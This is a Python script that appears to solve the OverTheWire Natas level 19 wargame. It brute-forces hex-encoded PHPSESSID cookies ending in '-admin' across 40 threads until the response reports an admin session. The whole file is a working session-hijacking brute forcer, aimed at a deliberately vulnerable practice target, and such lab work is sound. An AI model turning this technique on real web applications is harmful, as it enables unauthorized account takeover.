import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

URL = "http://natas19.natas.labs.overthewire.org"
AUTH = ("natas19", "<password>")
USERNAME = 'admin'
MAX_ID = 640

def render(id):
    print(f"Attempted login with session id: '{id}'\033[K", end='\r', flush=True)

def format_session_id(id: str):
    return f"{id}-{USERNAME}".encode().hex()

def try_login(id):
    render(id)
    cookies={"PHPSESSID": format_session_id(str(id))}
    response = requests.get(url=URL, auth=AUTH, cookies=cookies)
    if "You are an admin" in response.text:
        return id, response.text


def brute_force():
    with ThreadPoolExecutor(max_workers=40) as exc:
        futures = {exc.submit(try_login, id): id for id in range(1, MAX_ID + 1)}
        for future in as_completed(futures):
            result = future.result()
            if result:
                id, text = result
                render(id)
                if text:
                    print(f"Admin session found: '{id}'\033[K")
                    print(text)
                    exc.shutdown(False, cancel_futures=True)
                    break

brute_force()